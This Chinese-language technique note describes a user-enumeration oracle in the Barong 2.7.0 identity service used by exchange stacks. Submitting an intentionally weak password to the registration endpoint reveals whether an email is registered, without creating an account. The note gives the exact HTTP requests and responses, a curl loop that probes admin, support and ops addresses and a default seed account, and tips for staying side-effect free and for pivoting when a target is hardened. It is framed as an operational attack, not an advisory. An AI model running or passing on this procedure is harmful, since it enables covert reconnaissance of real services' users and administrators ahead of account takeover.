# Barong 2.7.0 注册接口邮箱存在性差分 oracle（identity.email.taken，零账号创建）

## 原理
POST /api/v2/barong/identity/users（注册端点）的模型校验会把「邮箱已存在」与「密码强度不足」两个错误
一起放进 422 的 errors 数组返回。关键技巧：提交**不满足强度策略的弱口令**（如单字符 `x`）时，
User.save 在校验阶段即失败、**不落库** —— 整个请求零副作用（不创建账号、不发邮件、不占注册配额），
但仍稳定暴露 errors 数组差异，构成无需认证、零副作用的存在性 oracle。

## 前置条件
- 目标暴露 Barong 的 /api/v2/barong/identity/users（Peatio/OpenDAX 交易所栈常见路径）；
- GET /api/v2/barong/identity/configs 显示 captcha_type=none（无验证码门槛），端点无需任何认证；
- 构造的 password 必须不满足强度策略（务必弱，如 `x`）—— 这是零副作用的关键前提。

## 判据（差分 oracle）
正对照（已存在邮箱）：
```
POST /api/v2/barong/identity/users HTTP/1.1
Host: <BARONG_HOST>
Content-Type: application/x-www-form-urlencoded

email=<候选>&password=x
```
→ HTTP 422 {"errors":["identity.email.taken","identity.password.requirements"]} = 邮箱已注册

负对照（不存在邮箱）：
同请求，email=<不存在候选>
→ HTTP 422 {"errors":["identity.password.requirements"]} = 不存在

## 阴性对照（别走的路）
登录端点 POST /api/v2/barong/identity/sessions 对存在/不存在用户均返回
HTTP 401 {"errors":["identity.session.invalid_params"]}，不构成 oracle —— 差分只在注册端点。

## 批量枚举
```bash
for e in admin@<域> support@<域> ops@<域> finance@<域> dev@<域> root@<域> info@<域>; do
  resp=$(curl -sS -X POST "https://<BARONG_HOST>/api/v2/barong/identity/users" \
    -d "email=$e&password=x")
  echo "$resp" | grep -q identity.email.taken && echo "[+] EXISTS: $e"
done
```
建议先打一个自建探针邮箱做负对照基线，再上候选清单；运营/管理员常用前缀
（admin/support/ops/finance/dev/root/info）+ 产品域名 + admin@barong.io（Barong 默认种子账号）命中率高。

## 失败时的常见原因
- 已存在邮箱也不返回 email.taken：目标已升级/加固为统一错误响应（新版 Barong 不再泄露），此路不通，
  换 resource/emails 通道或其他 oracle；
- 返回 403 或要求验证码：先 GET /api/v2/barong/identity/configs 看 captcha_type；非 none 则此路不通；
- password 意外满足强度策略：会真的创建账号（有副作用！），务必保持弱口令并先做负对照确认零副作用；
- Content-Type：实测 application/x-www-form-urlencoded 可用；JSON body 未见实测，优先表单格式。